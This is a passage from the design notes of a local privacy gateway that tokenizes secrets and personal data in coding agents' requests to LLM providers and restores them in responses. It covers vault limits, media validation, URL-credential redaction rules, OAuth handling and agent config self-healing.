  Bounded sniffing of mislabeled streaming responses recognizes known fields
  without a colon and continues past ignored fields, blank lines and comments
  until a marker appears.
  Matching selects the earliest start and the longest eligible token at that
  start after checking both boundaries. A candidate waits for enough context
  to resolve its right boundary. Only strict prefixes with an eligible left
  boundary retain bytes in the window. Shorter overlapping prefixes remain
  eligible when a longer one fails that boundary. Inner JSON backslash parity is updated as
  bytes arrive. A cursor marks sent bytes for amortized buffer reclamation, and
  incremental matching state is trimmed to the unsent suffix.
  Finished content and calls release their state.
  Truth expansion also has an output budget. On overflow,
  unsent pending data is discarded, an existing protocol error terminal frame
  is emitted and the request records an upstream failure. No completed event,
  missing parameter data or success marker is invented for failure/truncation.
- **In-memory vault** (decision D3): the token → truth restore index lives
  only in gateway process memory. The active pool holds 4096 entries; FIFO
  evictions move into a separate 4096-entry restore history and remain
  eligible for placeholder protection and response restoration. When both
  pools are full, new registrations fail closed with
  `kaya_gateway_vault_full`. The two pools also share a 32 MiB budget for original
  values and tokens. Failed privacy preparation or restore snapshot validation
  rolls back the current request's new mappings. Conflict
  adjudication (same token mapping to different truths, containment /
  crossing overlaps recognizable at restore boundaries) runs with the same
  semantics at the registration gate and at the final restore-snapshot
  validation, including crossing overlaps made up entirely of punctuation.
  Batch validation advances prefix and suffix fingerprints one byte at a time
  and checks matching candidates against the original bytes. Blank replacements
  from existing maps can suppress a value without registering the empty string
  as a restore mapping.
  **Never persisted, never in debug dumps.** After restart, each original
  value sent again is tokenized in the current format and its mapping is
  rebuilt. Older tokens with no mapping pass through to the agent as-is.
  After upgrading to the new PEM token format, resending the original PEM
  produces a new token. Pre-upgrade automatic PEM tokens therefore pass
  through as-is even if the original PEM is sent again.
- **Bounded request tokenization expansion**: in addition to the 64 MiB
  inbound body limit, each request has a 64 MiB allowance for positive byte
  growth. Each replacement spends this allowance, including repeated matches
  and growth from JSON escaping or base64 re-encoding of a text carrier.
  Shorter replacements do not refund the allowance. Unchanged history uses
  none of it. On overflow, the gateway rolls back mappings added by the
  request, sends nothing upstream, and returns HTTP 413 with
  `kaya_gateway_request_expansion_limit` in the inbound protocol. For long
  tokens, placeholder protection, snapshot validation and response restoration
  use an NFA with the same matching boundaries and conflict checks.
- **Malformed content requests**: a nonempty content request body that fails
  JSON parsing receives HTTP 400 with `kaya_gateway_invalid_request_body` in
  the inbound protocol. The gateway neither echoes the payload nor forwards
  it upstream. Valid native retrieval requests can still use an empty body.
- **User token map persisted** (spec §14.4): the user-maintained "truth →
  chosen token" mapping (the novel-character alias-table scenario; higher
  priority than automatic detection) lives at
  `~/.kaya/gateway/token-map.json` (0o600 atomic write, edited in the
  Settings gateway section via Tauri commands, never localStorage).
  Consistency with D3: the vault is an **automatic artifact** (rebuildable
  via content addressing — persisting it only adds sensitive surface); the
  user token map is **user-created data** (same precedent as the user
  placing a file into the trusted root) — different nature, different
  handling. Never in debug dumps; audit only records the entry count.
  The gateway reloads the map before opening its listener. An absent file
  is treated as an empty map. An unreadable or malformed file blocks startup
  until the user repairs it and retries.
- **Per-category failure actions** (spec §6.6/§14.6; these are the
  **prose / unknown-field** defaults — technical fields converge per the
  protocol field action matrix below): secrets (PEM blocks,
  vendor fixed-prefix keys, JWTs, URL credentials `user:pass@`) and
  structured PII (email / phone /
  national ID / bank card — Luhn-checked to cut false positives) are
  tokenized by default; the **high-entropy catch-all** only flags at
  Balanced (warn: `x-kaya-scrub: tokenized=0; warned=N` response header + app_log +
  counters, no rewrite), upgrades to tokenize at Strict, and Minimal only
  tokenizes the secret classes. **The gateway scrub level is an independent
  setting (decoupled on 2026-10-22; previously it mirrored Chat's global
  ScrubLevel read-only): since 2026-11-02 it defaults to Minimal (frontend
  label `strict`)**, which only auto-tokenizes named secrets and leaves PII
  untouched, avoiding realistic-surrogate and protocol-field false positives;
  Balanced / aggressive remain explicit opt-ins. It is edited directly via the
  select in the Settings gateway section. User-input guarding stays
  fixed at aggressive; tool-output scrubbing defaults to aggressive and can
  be adjusted under General. Both are independent of the gateway level. Migration: every
  pre-decoupling persisted level was a boot-push artifact (the control was
  never editable), so the first init of a build carrying this change
  rewrites it to the current default once and sets `scrub_level_decoupled`;
  levels already persisted after decoupling are never overwritten. The level
  is persisted in `~/.kaya/gateway/config.json`. **High-entropy catch-all
  exemption (one from the 2026-10-14 review follow-up, stated plainly)**:
  strings longer than 4 KB skip the entropy catch-all entirely (no redaction,
  no warning — a performance amplifier fix). **Since 2026-10-26 binary
  payloads go through precise media validation instead** (spec §8,
  `gateway/pipeline/media.rs`), and the old generic carrier-key heuristic
  ("JSON key in `data`/`url`/`image`/`image_url`/`file`/`file_data` with a
  base64-looking value is exempt") is **deleted**: a plain `data` field gets
  no privilege, which closes the channel where arbitrary text was
  base64-encoded and smuggled past named secret rules via a carrier key.
  The media exemption requires **all** of: ① the path is the current
  protocol's **exact** image / document / audio carrier (Anthropic `source.data`
  with `source.type:"base64"`, Chat `image_url.url` / `input_audio.data`,
  Responses `input_image.image_url` / `input_file.file_data` /
  `input_audio.audio_data`, including equivalent parts inside Responses tool
  `output[]`). The exemption applies only to string leaves: Chat accepts
  `image_url.url` / `input_audio.data` / `file.file_data`; Responses also
  accepts one object layer with image `url|data`, file `file_data|data`, or
  audio `audio_data|data` leaves. Objects/arrays beneath those keys and extra
  keys are scanned as Unknown, without recursively inheriting a media
  exemption; ② declarations agree (the data-URL MIME prefix × the sibling
  `media_type` / audio `format`, trimmed and lowercased; `wav` maps to
  `audio/wav`, `mp3` to `audio/mpeg`; the RFC 2397 scheme and `;base64,`
  marker are case-insensitive; no declaration at all fails closed). The
  marker and MIME type are read from the prefix. A malformed URL's payload
  is never copied into the MIME type.
  Only precise audio carriers collect `format`; other business `format`
  fields stay Unknown and neither supply MIME nor create conflicts. An
  absent `format` may use a valid MIME declaration; an explicit unknown,
  nonempty format is Unsupported. Explicit null, object, array, non-string,
  or blank `format` / `media_type` declarations are Invalid and cannot be
  masked by another valid source. Outer-part and single-layer carrier
  declarations are merged: malformed/known-conflicting declarations take
  Invalid precedence over Unsupported formats, before payload length or
  alphabet candidate checks. Declaration state is restored between parts.
  Precise audio string leaves have no plain-text or remote-URL semantics
  and always undergo strict media validation: short/empty strings,
  URL-safe characters, newlines and wrong headers cannot fall back to text.
  Image/file carriers retain candidate checks, allowing ordinary remote
  image URLs to use the text rules;
  ③ base64
  uses an explicit STANDARD / STANDARD_NO_PAD form (URL-safe `-` / `_`,
  mid-string padding and non-zero trailing bits are rejected); ④ the decoded
  header matches the declared media type (PNG / JPEG / GIF / WebP / PDF / WAV /
  MP3); ⑤ decode and scan are bounded (the request-body cap is the bound).
  Binary media validation checks the entire base64 payload with a fixed-size
  buffer and retains only the file header and any required MPEG frame header.
  Satisfying all five means **Preserve**: the payload is byte-identical and
  named secret / PII / entropy rules **never scan the base64**. A `text/*`
  carrier is decoded (bounded) to UTF-8 and goes through the action matrix
  in **prose context**: if anything is rewritten the carrier is rebuilt with
  the original engine and data-URL prefix (still valid), and with no hits the
  original base64 is kept byte-identical. WAV (`format=wav` / `audio/wav`) and
  MP3 (`format=mp3` / `audio/mpeg`) use the same strict base64 and magic checks
  (RIFF/WAVE; a structurally complete ID3v2 tag — 10-byte header, major version
  2/3/4, no reserved flag bits, synchsafe size, a complete additional 10-byte
  footer when the v2.4 footer flag is set, and a valid MPEG audio frame
  header when anything follows the tag — or a valid MPEG audio frame header).
  **Unsupported types**
  (other audio / video / octet-stream / empty MIME, …), **conflicting declarations** and
  **validation failures** (invalid base64 / wrong magic / non-UTF-8 text
  carrier) are **rejected with a structured 400 and never forwarded
  upstream** (fixed sentinels `kaya_gateway_invalid_inline_media` /
  `kaya_gateway_unsupported_inline_media`; the error body carries only the
  sentinel plus one fixed English sentence — no payload original, base64
  fragment or decoded text; warn-level app_log
  `gateway_inline_media_rejected` records only agent + sentinel). It never
  degrades into random fragment replacement inside the base64 stream.
  **Detection blind spot, stated plainly**: header validation only blocks
  simple text disguises — arbitrary bytes behind a valid image / PDF / audio
  header can still carry sensitive information (text inside binary content is
  outside the text-regex coverage), so "header verified" is **not** "safe";
  binary carriers that are not recognized as precise media still go through
  the text rules. Since
  2026-10-24, **the gateway pipeline alone** also exempts public protocol IDs
  (`call_` / `toolu_` / `tool_` / `fc_` / `resp_` / `msg_` prefixes plus a
  base64url body of at least 16 characters): these are protocol correlation
  identifiers, not credentials, and the exemption applies only after the
  entropy catch-all fires (level-independent: identical at minimal /
  balanced / strict). Chat scrubbing and its TS mirror are unchanged.
  The exemption applies only to clean protocol IDs: `_` is a word character, so
  `\b`-anchored named rules can miss at either end of a "protocol prefix plus
  embedded secret" shape. Before the exemption the named rules are therefore
  re-scanned on the ID body and the scan covers **every start/end boundary form
  inside the body**: once verbatim (secret starting at the body start, or
  separated by `-`), plus a relaxed scan for bodies containing `_`, where it counts as a word
  boundary (both text and pattern replace `_` with a non-word sentinel, which is
  equivalent to treating `_` as a separator; this covers `call_x_gho_…` and
  `call_gho_…_x`). Named secret / PII hits win: `call_sk-…` / `toolu_gho_…` /
  `resp_sbp_…` are still tokenized. The bare `sk-` rule now uses a post-filter
  boundary (reject only when the preceding byte is a letter or digit) instead
  of `\b`, so boundary forms such as `token_sk-…` hit too. Rescans share the
  request's candidate budget. An identical span found by the same rule
  counts once. The full body is eligible for rescans, and non-overlapping
  matches bound their total body length by the text length. The exemption
  requires that the body actually entered the rescan set — otherwise it
  fails closed: the span is neither exempted nor downgraded to Warned, but
  tokenized like any other ciphertext span (third review round, 2026-10-24:
  the former 256-byte cap let a named secret inside an oversized ID travel
  upstream verbatim at balanced level).
- **URL credentials (introduced 2026-11-25, boundaries and coverage
  converged in the 2026-11-26 second review)**: Chat scrub's
  `password-in-url` (DB protocols) and `url-credentials` (any scheme)
  regexes greedily consume inside the authority and backtrack to the last
  `@`; the category is unchanged. The general rule's username is either a
  plain user or `//` followed by an optional user — the latter allows empty
  usernames such as `https://:pass@host` / `//:pass@host` (consistent with
  the DB-protocol rule) — and its password allows both colons and `@`; a
  multi-colon password with `@` (e.g.
  `https://user:pa:ss:word@final@host`) consumes the whole userinfo at once
  and leaves no `pa` prefix. Pre-fix, a password containing `@` was redacted
  only up to the first `@`, leaking the rest of the password and the host.
  **Password boundaries = userinfo-illegal / structurally ambiguous
  characters** (mirrored byte-for-byte on both sides): `/`, whitespace,
  `"`, backslash, `{` `}`; the DB-protocol rule
  additionally allows `[` `]` (anchored on `://`, so the regex cannot start
  inside a placeholder), while the general rule keeps `[` `]` as boundaries
  (they would otherwise swallow one side of a `[REDACTED:...]`
  placeholder). **RFC 3986 sub-delims (`! $ & ' ( ) * + , ; =`) and
  unreserved (`- . _ ~`) are no longer boundaries**: the previous revision
  excluded them, so legitimate passwords such as
  `postgres://app:p,ss@host` / `https://user:p&ss@host` / `p(1)` /
  `p;ss` left the **whole URL unredacted** (far worse than
  over-redaction; second-review B4). `^` `|` `` ` `` `<` `>` are restored
  too (third-review m-c): they are neither JSON structure nor host / path
  separators, and treating them as boundaries likewise dropped passwords
  base already covered; the username class is restored in lockstep,
  otherwise the plain branch starts at a username suffix and leaves a
  `user^`-style prefix in the clear. `?` `#` are not boundaries either:
  they belong to the query / fragment after the authority, and swallowing
  them conservatively preserves the path
  (`postgres://app:P@ss?w0rd@host` disappears whole). A lone `"` already
  stops minified-JSON cross-field swallowing; unquoted CSV / single-quoted
  strings use `,` `'` as legal sub-delims, so an adjacent cell may be
  swallowed too — **over-redaction in the safe direction, never a password
  leak**.
  **`PASS+@` needs at least one character**: an empty password is not a
  credential. `cc:@alice` / `To:@team` / `https://user:@host` / `//a:@b`
  are left untouched (second-review B5; the TS linear scanner used to treat
  the terminating `@` as a password character and over-redacted; it now
  matches the shared regex exactly).
  **Bare userinfo keeps base coverage** (second-review B6): in base's
  `USER:PASS@` the `:` could come from the scheme, so
  `https://user@example.com/x` was redacted; the previous revision lost
  that when tightening the username class. A dedicated branch
  `SCHEME://USER+@` (USER non-empty, without `:` `@` `/`) restores it with
  base's span — starting at the scheme, including `://user@` — so
  `https://user@example.com/x` → `[REDACTED:url-credentials]example.com/x`,
  and `http://token@localhost:8080` /
  `ssh://git@github.com:22/org/repo.git` likewise. Existing `user:pass@`
  spans are unchanged.
  **Boundary stated plainly (no full-coverage claim)**: `/` (and, for the
  general rule, `[` `]`) remains an authority boundary. A password
  containing these characters unencoded is **syntactically
  indistinguishable** from a valid host / path — `https://user:p@ss/x@host`
  legally parses as userinfo `user:p@` + host `ss` + path `/x@host`. Such
  inputs are therefore redacted only up to the authority boundary
  (`[REDACTED]ss/x@host`), and whatever follows `/` is kept as host / path.
  That is the RFC 3986 parse, not a "looks-redacted" illusion. For full
  coverage, percent-encode (`@`→`%40`, `/`→`%2F`). Do **not** swallow the
  path unconditionally just to hide a malformed password.
  **A second class of boundary is not syntactic ambiguity but structural
  characters**: `"`, backslash and `{` `}` are still outside the password
  segment — `"` stops minified-JSON cross-field swallowing, `{` `}` stop
  object boundaries, and backslash is a JSON / escape structure character.
  Unencoded passwords containing them are **not guaranteed full coverage**
  (percent-encode instead); this is distinct from the `/` authority
  ambiguity and must not be conflated with it.
  One more known trade-off: a path-less URL whose query / fragment also
  contains `@` (`https://user:pass@host?email=a@b`) swallows the host
  segment too — over-redaction in the safe direction, never a leak
  (locked by a fixture).
  **Scope**: only `scheme://user:pass@` and `scheme://user@` carry an
  authority; `http:/user@host` (single slash) has none and is out of scope.
  **Gateway and backtracking**: the same rules enter the gateway rule table
  (`gateway_rules()`, end of the secret block, before PII, password-in-url
  ahead of url-credentials) as Generic shape, default-redacted, no post
  filter; Minimal / Balanced / Strict all tokenize them and `TokenRestorer`
  restores them byte-for-byte. A URL credential token sits directly next to
  the host, so the gateway uses the existing "complete identifier actually
  produced" restore unit (token + host): only tokens go upstream, the
  response restores byte-for-byte (2026-11-26 review M4 end-to-end test).
  **Existing placeholders embedded in a longer identifier round-trip
  precisely through the existing unit expansion**: in
  `https://<existing placeholder>@host` the placeholder sits next to `@` + a
  letter, so `has_token_boundaries` treats it as part of a longer identifier
  and it is not a standalone protected span; the URL rule then registers the
  whole thing plus the host as an expanded restore unit (existing design) —
  only the new Generic token goes upstream (no truth, no original userinfo),
  and the response restores the client's bytes exactly through that unit.
  This is the same semantics as
  `token_fragment_inside_longer_e4_string_is_not_shielded` /
  `embedded_user_mapping_round_trips_whole_identifier_units`: not a leak, and
  not an extra fail-closed case. Genuine **cross-restore-boundary** partial
  overlaps (a credential span truly intersecting a standalone placeholder,
  e.g. `postgres://app:<placeholder>:tail@db`) still fail closed with
  `ProtectedSecretOverlap`.
  **Chat-side backtracking**: on colon-dense input the JS backtracking
  engine rescans quadratically ("any start position + unbounded password
  segment"; measured 64 KiB ≈ 1.4 s, 128 KiB ≈ 5.8 s). The TS production
  path uses the linear `scanUrlCredentials` scanner (semantically identical
  to the shared regex: handwritten corpus + fixed-seed 50k-case
  differential fuzz, length ≤32, no random seed, no wall-clock threshold);
  the Rust `regex` automaton is linear by construction. The scan path
  applies `filter` per span (no silent bypass).
- **Protocol-aware action matrix** (2026-10-26, spec §5/§6): outbound
  tokenization no longer treats every string alike. The gateway derives a
  field context per string **from the inbound protocol** (Anthropic / OpenAI
  Chat / OpenAI Responses) — prose / code-or-tool payload / tool result /
  protocol metadata / signed thinking / inline media / unknown — and then decides the action
  from "content kind x match confidence x level". Hits carry one of four
  confidences: **named secret** (vendor fixed-prefix keys, JWTs, PEM blocks,
  the user's explicit token map), **validated PII**, **pattern PII**, and
  the **high-entropy catch-all**.
  - **Named secrets entering text scanning are tokenized in every field kind and at every level** —
    protocol metadata and tool payloads are **not** a bypass for named
    secrets. The precise opaque fields and validated binary carriers below do not enter text scanning.
  - **Validated PII** (an 18-digit national ID that passes the GB11643
    check digit **and** whose digits 7-14 form a real calendar date; bank
    cards that passed the Luhn gate and are not excluded as epoch-ms /
    public test cards): it is **not waved through just because it sits in a
    tool field** — in prose it is tokenized at balanced / strict, and in
    **tool payloads / tool results it is tokenized as well** (a real card
    number must not travel upstream verbatim merely because a tool returned
    it); the Minimal level never rewrites it.
  - **Pattern PII** (plain email / phone / 17-19 digit runs that fail the
    check-digit or date gate, plus credit-card candidates excluded as
    epoch-ms): in prose / unknown fields it is tokenized at balanced /
    strict — **the one exception is low-confidence national IDs in prose at
    balanced, which are observed only** (`prose_low_confidence_id_cn_observed`:
    the invalid shape has a large false-positive surface); in **tool payloads
    / tool results it is observed but not rewritten** (one warn hit is
    recorded). Previously a phone-shaped fragment in those fields was
    rewritten, which corrupted function-argument JSON and tool results; use
    the **user token map** when real emails / phones must be protected.
  - **Numeric precision and public fixtures** (landed 2026-10-26, spec §9):
    a pure 13-digit run inside 2001-01-01 – 2035-12-31 (Unix milliseconds) is
    not tokenized and is recorded as `epoch_ms_excluded` (all levels, all
    field kinds). Card candidates end at the last digit, so trailing spaces
    and hyphens do not affect the timestamp check. A numeric substring of a
    complete UUID with a standard version and variant does not count as a card hit.
    The public payment-test-card constants and RFC reserved
    documentation domains (`example.com` / `net` / `org`, anything ending in
    `.invalid` / `.test` / `.example`) are exact-match Preserved
    (`public_fixture_preserved`) — the lists contain public constants only,
    no fuzzy matching, and **user token-map entries are never exempted**. The
    AWS IAM documentation access-key-ID example `AKIAIOSFODNN7EXAMPLE` is also
    an exact public fixture (including when the entropy rule sees the same
    string); similar AKIA-shaped values and secret access keys are not exempted.
  - **High-entropy catch-all**: in prose / unknown fields it only flags at
    balanced / minimal and tokenizes at strict; in **tool payloads / tool
    results it is observed only at every level** (strict no longer rewrites
    unnamed high-entropy identifiers in technical fields, so protocol
    structure is never broken).
  - **Protocol metadata** (`id` / `type` / `name` / `tool_call_id` etc.): PII
    and entropy hits are **never rewritten** (previously a phone-shaped
    fragment inside `tool_call_id` was rewritten and the upstream call
    failed). This includes the Chat assistant's `audio.id`, the Anthropic
    `file_id` in a `type=file` image or document source, string-valued Responses
    `input_image.file_id`, and named tool selections that match a tool declared in
    the same request. Malformed objects and business fields with the same name
    remain subject to unknown-content scanning. The gateway replaces
    a resolved top-level `kaya/` model alias with the upstream model without
    generating a privacy hit. Content and nested fields still go through scanning.
  - **Tool definitions** (Chat `tools[].function.parameters`, Anthropic
    `tools[].input_schema`, Anthropic `server_tool_use.input`, …) are
    **technical payloads**: example values inside a schema are observed, not
    rewritten.
  - **Inline media** (exact image / document / audio carrier paths, including
    the real Responses wire forms where `input_image.image_url`,
    `input_file.file_data` and `input_audio.audio_data` are plain strings;
    matching parts inside `function_call_output.output[]` /
    `custom_tool_call_output.output[]` use the same precise media path, while
    text parts remain tool results): once
    path, declaration, base64 form and file header all validate, the payload
    is **Preserved byte-for-byte** and PII / entropy / named-secret rules
    **never scan the base64**; a validation failure is a structured 400 per
    the precise media rules above (never degraded into rewriting).
  - **Protocol-integrity fields (2026-11-02)**: Responses `reasoning.id` /
    `reasoning.encrypted_content` / `previous_response_id` / `conversation`, and
    Anthropic `thinking.signature` / `redacted_thinking.data`, are bound, signed,
    or opaque server-history references. Only string scalars (and null) are
    preserved at every level without text-rule scanning. In a `conversation`
    object, only a string `id` receives this exemption; extra fields and
    incorrectly typed objects / arrays are scanned as unknown fields. Within
    Responses `input[]`, typed `encrypted_content` parts preserve the scalar
    string/null field within `agent_message.content[]` with string
    `author` and `recipient`, and within `function_call_output.output[]` or
    `custom_tool_call_output.output[]` with string `call_id`. An all-string
    `encrypted_function_args` array on a valid `function_call` is scanned as
    protocol metadata on requests and preserved on responses. `custom_tool_call` /
    `custom_tool_call_output` / `item_reference` `id` / `call_id` / `input` /
    `output` use the existing `function_call` classifications. If a JSON object
    key matches a named secret, it cannot be rewritten without breaking the
    structure: the whole request is rejected with HTTP 400
    `kaya_gateway_protocol_integrity` and zero upstream requests, never silently
    passed through.
  - **Signed-thinking round trips (2026-11-04)**: an Anthropic direct
    `messages[].content[]` block is eligible only when the message's `role` is
    exactly `assistant`, its `type` is `thinking`, `thinking` is a string, and
    `signature` is a non-whitespace string. Its body and signature are preserved
    at Minimal/Balanced/Strict. The body bypasses all tokenization, including
    named secrets, PII, explicit user mappings and existing placeholders; it
    creates no vault entries, restore references, privacy hits or detail records.
    **The gateway checks protocol position and types, not the signature or the
    upstream origin**: matching bodies can contain sensitive values and still
    travel upstream unchanged. This is an explicit privacy exception to preserve
    signed history. Decoded string values remain exact; the JSON carrier still
    uses the existing serializer. Extra fields, malformed bodies, missing/blank/
    incorrectly typed signatures, other roles, tool arguments, nested tool
    results and same-named objects in other protocols receive no body exemption.
    A non-eligible signed body that would be rewritten still rejects the whole
    request with content-free diagnostics. JSON-key integrity checks still run.
  - **Unknown fields** keep the previous level semantics — a new field can
    never be used to bypass secret detection.
  **The Minimal level never auto-rewrites PII in any field** (prose, tool
  payloads and tool results alike) — consistent with the existing "secret
  classes only" rule. A PII hit in a tool field at Minimal is therefore an
  *observation*, not a tokenization; do not read those two statistics as
  one.
  **Response restore scope (2026-11-02)**: only tokens actually referenced or newly
  generated by the current request are restored. The complete historical mapping
  is retained only when a Responses request carries a non-empty string
  `previous_response_id`, a non-empty string `conversation`, or a conversation
  object with a non-empty `id`, because server-side history may reference tokens
  outside the request body. `null`, empty strings, wrong types and empty objects
  do not enable full-history restore. Request-reference collection and response
  restoration share the same boundary rules: direct adjacency to a letter or
  digit, or a link through `._@-` to a letter or digit on the other side, makes
  the token part of a longer identifier and blocks restoration. Standalone
  punctuation such as sentence periods, Markdown underscores and standalone
  hyphens does not block it. During streaming, held-back bytes on the right are
  real context rather than a synthetic EOF at the safe-prefix end. JSON / SSE
  carriers evaluate boundaries using decoded `\n` / `\uXXXX` characters. A match
  cannot start inside an escape in inner tool-argument JSON, even across chunks.
  Verified strict prefixes of long tokens are checked incrementally as bytes
  arrive. A mismatch or a completed prefix resumes full matching. Long-prefix candidates
  count only the bytes actually compared toward the budget and remain pending when it
  is exhausted. Restored truths are
  JSON-string escaped, so multi-line values such as PEM cannot break the response
  frame; upstream `content-length` is stripped, so variable-length restoration
  cannot truncate the response.
  Hits additionally carry the **field path (RFC6901 JSON pointer) / content
  kind / confidence / decision reason**, and those only travel in the local
  privacy-detail channel (§8.4); request events and logs remain
  content-free.
- **Unknown paths pass through with marking by default** (decisions D8/E1):
  paths outside the endpoint allowlist pass through + warn-level app_log +
  audit count by default (fail-closed rejection would break agent
  functionality — rejecting count_tokens kills auto-compact); a dedicated
  toggle in the Settings gateway section switches to strict rejection and is
  **not linked to the ScrubLevel**. Content-bearing endpoints (including
  `/v1/messages/count_tokens` and family) always go through the hook
  pipeline; metadata endpoints (`/v1/models` etc.) pass straight through.
- **Placeholder and key invariants** (spec §7.1/§15.2): in gateway form the
  api_key written into agent config files is a per-agent random placeholder
  token (`kayagw_<agent_id>_<random>`), and the model is the self-describing
  `kaya/<slug>` alias (slugs are frozen immutable; since 2026-10-16 they are
  model-scoped, falling back to `kaya/<legacy_entry_id>` →
  `kaya/<provider_id>` when absent — so a lost binding can be rebuilt via
  adoption). A verified placeholder token retains only the agent identity,
  compatibility bound route and Codex-specific capabilities; since 2026-11-26
  it is no longer an admission requirement. Missing, unknown or arbitrary
  non-placeholder tokens use the full catalog, resolving the inbound protocol
  and alias to exactly one route. Missing models, raw names, unknown,
  cross-family or ambiguous aliases return a structured 400 with zero upstream
  traffic, and audit/usage attribution is fixed to `unauthenticated`.
  `/v1/models` uses the bound protocol for a verified token and the OpenAI Chat
  view without one. Without a verified token, no binding route is used at all:
  `strict_unknown=true` unknown paths take precedence over tokenless
  `CatalogOnly` non-content rejection and return 403
  `kaya_gateway_unknown_path`, while `strict_unknown=false` unknown pass-through
  paths and non-self-answered metadata requests (such as `POST /v1/models`)
  return a structured 404 `kaya_gateway_no_route` instead of guessing an
  upstream, regardless of whether unrelated bindings exist.
  **Placeholder tokens and aliases never leave the gateway** (a hard
  assertion after auth injection, aligned with CC Switch's "PROXY_MANAGED
  must not be sent upstream"); real keys live only in the keychain and in
  gateway process memory — **while the gateway is enabled, bound entries'
  keys reside in gateway process memory** (previously keys were only read
  out transiently when writing configs or probing). Since 2026-10-14
  (Phase 1.6, full catalog + per-request routing) the in-memory snapshot
  holds keys for **all** library entries (previously bound entries only) —
  still memory-only, never persisted, never leaving the gateway process. The layering discipline
  that kaya-core never touches the keychain holds: the gateway core receives
  entries / keys / bindings exclusively as in-memory snapshots pushed by the
  shell layer — it never reads the library file or the keychain itself.
  Inbound binds 127.0.0.1 only. Arbitrary inbound Authorization / x-api-key
  headers are stripped before upstream transmission; upstream credentials
  come only from the current route snapshot.
- **The same invariants for OAuth credentials on the gateway side
  (2026-10-17, Phase 3 Task 6)**: an attached OAuth provider's agent config
  is **byte-for-byte the same shape** as api_key — still a per-agent
  placeholder token plus the `kaya/<slug>` alias, and **the OAuth access /
  refresh token never lands in agent config files**. The gateway snapshot
  carries the bearer resolved by the shell (`resolve_bearer`: keychain
  token bundle / `AuthRuntime` in-memory cache; sync pushes do zero
  network, only awaitable trigger points do a near-expiry refresh), and
  each route carries an explicit auth scheme — OAuth is always
  `Authorization: Bearer` (api_key + anthropic family remain `x-api-key`).
  On the first upstream 401 the gateway force-refreshes via the shell hook
  and **replays exactly once** (the new bearer replaces the route
  atomically only after the placeholder / alias hard assertions pass). A
  second 401 carries that attempt's bearer for a conditional check: **the
  route bearer is cleared and the expired marker is set only if it is still
  the current credential** (the UI prompts a re-login). If another request or
  a re-login has already installed a new bearer, the late old 401 must not
  mask or clear it. Route replacement and clearing are both expected-bearer
  compare-and-swap operations under the snapshot write lock. A failed refresh
  passes the 401 through unchanged; **no-credential** failures also clear the
  route bearer only when the expected bearer still matches (becoming
  Passthrough), while transient failures keep the route for a later retry. **The gateway holds only the resolved access bearer,
  in process memory and never on disk**; the OAuth token bundle (access /
  refresh) is persisted only in the system keychain (§8), and the **refresh
  token is never handed to the gateway router** — it is used only inside the
  shell's refresh hook. Gateway audit records zero content (only the actual
  route's `<provider_id>:<model_id>` and category counts). OAuth providers
  do not read leftover api_key keychain entries (a stale key from before an
  auth_kind switch has no effect). **Endpoint allowlist (review C-1)**: every
  enabled endpoint of an OAuth provider must share the **same scheme + host +
  port** as an endpoint declared by the catalog preset — validated on save
  and again on every credential resolution (zero network, fail-closed). If a
  hand-edited library, a restored backup or a UI typo points base_url at
  another host, the real access token (including a freshly refreshed one) is
  never sent there.
- **Zero-content audit** (spec §5/T12, hard invariant): hit events land in
  the audit JSONL (kind `gateway-scrub`, session fixed `"gateway"`) with
  only category counts / byte counts / path / agent / action — **never the
  body, truths, or restored token values** (same doctrine as the existing
  scrub, locked by tests). Audit-write failures leave a warn-level app_log
  line in the other sink (forwarding never blocks).

**Degradation and self-healing** (spec §3.3/§14.3/§14.5/§15.7; 2026-10-14
strict-boundary re-meaning):

- **Write-back on exit (revocation)**: on graceful app exit / gateway stop,
  the kaya-managed traces in bound agents' configs are **revoked**
  (`unapply_config`, idempotent, user-owned config untouched) — under the
  strict boundary kaya no longer writes back any direct config (real base_url
  / key never land in agent configs); the next launch re-attaches them to
  gateway form if the gateway is enabled.
- **Boot reconciliation self-healing**: a killed process gets no write-back
  chance (the dead-config window) — boot reconciles "config form vs gateway
  process state": config pointing at the gateway while the gateway isn't
  running → immediate revocation of the kaya-managed config + warn-level
  app_log. **Inside the window the symptom is agent requests failing with
  connection errors; relaunching kaya heals it.**
- **Running agents can't be saved** (declared expected behavior): write-back
  / reconciliation only fixes configs for agents started *in the future*;
  an agent process that is **already running** when the gateway stops or
  crashes (env already injected with `ANTHROPIC_BASE_URL` etc.) keeps
  pointing at the dead port, and its requests fail until the user restarts
  that agent (see §12).
- **Global mutual exclusion between dev/prod variants**:
  `~/.kaya/gateway/owner.json` (variant + pid + port, 0o600) declares
  ownership; a later-launched variant that finds the gateway held by another
  variant greys out its own toggle and never touches configs; boot
  reconciliation also cleans up stale owners.

**Attach and detach: the per-agent toggle and drift adjudication**
(2026-10-14, Phase 1.5, spec §17, user-decided; same-day strict-boundary
follow-up):

- **Strict boundary (2026-10-14): only two expected config forms remain** —
  gateway form (all preconditions met: gateway enabled && `via_gateway ==
  true` && claude not excluded && entry has a key) and **Revoke (no kaya
  config)**: everything else (gateway off / via=false / no key / claude
  excluded) always runs `unapply_config` to strip the kaya marker keys
  (idempotent, user-owned config untouched); when no kaya trace remains,
  sync never adds config back. **The direct expected form is eliminated
  entirely: real base_url / key never land in agent config files** (every
  former "write back to direct" degradation path now revokes instead).
- **Enabling the gateway never rewrites any agent config**: the master
  toggle only starts the 127.0.0.1 listener; routing through the gateway is
  a **per-agent toggle** ("Route via gateway", on each bound card in the
  Agents panel), and **new bindings default to via=true (attached through
  the gateway)**. Flipping the toggle is what triggers that agent's Revoke ↔
  gateway form migration — config writes still go through the sync
  convergence loop (the `expected_form` gateway precondition: "enabled &&
  via_gateway && not claude-excluded && has key"); the write entry point is
  unchanged.
- **The toggle state persists with the binding** (the library file's
  `bindings` values are objects — since the 2026-10-16 provider-hierarchy
  refactor, `{provider_id, model_id, via_gateway, kaya_managed?}`): legacy
  bindings (bare strings, or legacy carriers without `model_id`) are
  backfilled once on first read and persisted;
  the backfilled via value is **gateway enabled || the agent's on-disk config is
  in gateway form** (gateway on → true, zero disturbance; crash-residue
  gateway form → true, preserving participant semantics; otherwise false),
  and the field is never absent afterwards.
- **Adjudication when the user edits configs (three states)**: an attached
  config matching the expectation → untouched; **partial modification**
  (kaya marker present, values changed externally) → never overwritten and
  never reverted, a warn-level app_log (`drift_conflict:<agent>`) plus a
  "modified outside kaya" badge on the panel, waiting for an explicit
  "Re-attach"; **the kaya-managed block fully removed** → treated as a
  deliberate detach: kaya performs **zero config writes** (the user has
  already removed kaya's traces themselves), sync only persists
  `via_gateway=false` and leaves an info-level log
